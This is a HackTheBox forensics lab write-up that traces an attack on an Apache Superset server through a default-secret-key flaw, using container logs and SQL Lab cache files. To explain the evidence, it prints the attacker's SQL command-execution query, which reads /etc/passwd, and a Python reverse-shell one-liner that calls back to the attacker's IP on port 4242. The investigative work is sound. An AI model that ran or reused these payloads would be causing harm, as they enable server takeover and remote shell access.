---
title: Whale Secret
date: 2026-12-05
summary: An Apache Superset 2.0.0 server running in Docker is taken over through a known default secret key. The attacker runs system commands from SQL Lab, then plants a pickled Python reverse shell in the metadata database.
platform: HackTheBox
category: Incident Response / Container Forensics
image: /uploads/whale-secret-logo.png
featured: false
skills:
  - "Linux and container forensics: Linux incident response triage (UAC)"
  - "Linux and container forensics: Docker container forensics"
  - "Log analysis: Web, WAF and IIS log analysis"
  - "Malware analysis: Reverse shell payload analysis"
  - "Investigation and reporting: Initial access and root cause analysis"
  - "Investigation and reporting: MITRE ATT&CK mapping"
tools:
  - UAC triage
  - Docker container logs
  - binwalk
  - strings / grep
  - CyberChef
mitre:
  - T1595.002
  - T1190
  - T1606.001
  - T1059.004
  - T1059.006
  - T1087.001
  - T1571
tags:
  - Digital forensics
  - Sherlock
draft: false
---

**Victim:** Linux server running Apache Superset in Docker (`192.168.194.128`)

## Scenario

The evidence is a UAC triage collection from a Linux server that runs its applications in Docker, plus a copy of the SQL Lab cache files. Most of the story is in the container logs under `/var/lib/docker/containers/` and in those cache files. All times below are **UTC**, on 1 November 2025.

***

## Tasks

### Task 1: The vulnerable server

> What was the IP and port of the vulnerable server?

The `*-json.log` files record every web request to the containers. The `Referer` field in these requests shows the address clients used to reach the application.

![Server address in a container log](/uploads/whale-secret-01.png)

**Answer:** `192.168.194.128:8088`

### Task 2: The vulnerable software

> What was the name of the vulnerable software hosted on the system?

UAC saved the output of `docker image ls --all` in `live_response/containers`. It lists two Apache Superset images, one of them the old `2.0.0` release.

![Docker image list](/uploads/whale-secret-02.png)

**Answer:** `Apache Superset`

### Task 3: The attacker's IP

> What was the IP of the malicious threat actor?

`192.168.194.129` appears at 19:24:02 with a Linux Firefox browser, then sends repeated `POST /login/` requests that end back on the login page. At 19:25:43 the same address runs the Nmap Scripting Engine against the server.

![First requests from the attacker](/uploads/whale-secret-03.png)

**Answer:** `192.168.194.129`

### Task 4: The exploited CVE

> What CVE did the malicious actor exploit?

I searched for remote code execution flaws in Superset 2.0.0.

![Search result for Superset 2.0.0](/uploads/whale-secret-04.png)

**CVE-2023-27524** affects Apache Superset up to 2.0.1. Installations that keep a default `SECRET_KEY` let anyone forge a session cookie and log in as an administrator ([Horizon3.ai](https://horizon3.ai/attack-research/disclosures/cve-2023-27524-insecure-default-configuration-in-apache-superset-leads-to-remote-code-execution/)).

**Answer:** `CVE-2023-27524`

### Task 5: The User-Agent

> What User-Agent did the malicious actor use while exploiting the vulnerability?

After the scan, the requests from the attacker switch from a browser to a Python script.

![python-requests entries in the log](/uploads/whale-secret-05.png)

**Answer:** `python-requests/2.26.0`

### Task 6: First use of the exploit

> At what time did the malicious actor first use the exploit?

The first scripted `GET /login/` is at **19:26:14**, visible in the screenshot above. At 19:26:17 the same request returns `302` instead of the login page, which is what an accepted forged cookie would look like.

**Answer:** `2025-11-01 19:26:14`

### Task 7: Time of the first system command

> At what time was the first system command executed through the exploit?

The logs do not show what was run inside the application. The SQL Lab cache files do. I extracted them with `binwalk` and searched the output for likely keywords such as `cmd`:

![Commands found in the extracted cache files](/uploads/whale-secret-06.png)

The attacker used PostgreSQL's `COPY ... FROM PROGRAM` to run operating system commands. Each cached result has a `changedOn` timestamp, and the earliest one for a system command is **19:27:41**.

![changedOn timestamp of the first command](/uploads/whale-secret-07.png)

**Answer:** `2025-11-01 19:27:41`

### Task 8: The first system command

> What was the first system command executed through the exploit?

```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'ls /etc/passwd';
SELECT * FROM cmd_exec;
```

The attacker checked that the file existed, then read it with `cat /etc/passwd` at 19:28:10.

**Answer:** `ls /etc/passwd`

### Task 9: Reverse shell port

> Which port did the reverse shell connect to?

At 19:28:38 another cached query overwrites the `value` column of Superset's `key_value` table with a long hex string:

![Hex payload written to key_value](/uploads/whale-secret-08.png)

Decoding it in CyberChef gives a Python pickle that calls `os.system` to open a reverse shell:

![Decoded pickle payload](/uploads/whale-secret-09.png)

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.194.129",4242));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

Superset unpickles values from this table, so loading the poisoned entry would run the code on the web server. This matches a second flaw, [CVE-2023-37941](https://nvd.nist.gov/vuln/detail/CVE-2023-37941). The evidence here shows the payload being planted and its destination, not the connection itself.

**Answer:** `4242`

***

## Lessons learned

**What I learned**

- Investigating a Docker host through its container log files.
- Finding the CVE that belongs to a vulnerable application and version.
- Handling unfamiliar cache files by extracting them with `binwalk`.

**What to take away**

- Set a unique, random `SECRET_KEY` and upgrade Superset.
- Do not let the database account used by SQL Lab run `COPY ... FROM PROGRAM`.
- Application caches can keep the exact queries an attacker ran. Collect them during triage.

***

## References

- [Horizon3.ai: CVE-2023-27524](https://horizon3.ai/attack-research/disclosures/cve-2023-27524-insecure-default-configuration-in-apache-superset-leads-to-remote-code-execution/)
- [NVD: CVE-2023-27524](https://nvd.nist.gov/vuln/detail/CVE-2023-27524)
- [NVD: CVE-2023-37941](https://nvd.nist.gov/vuln/detail/CVE-2023-37941)
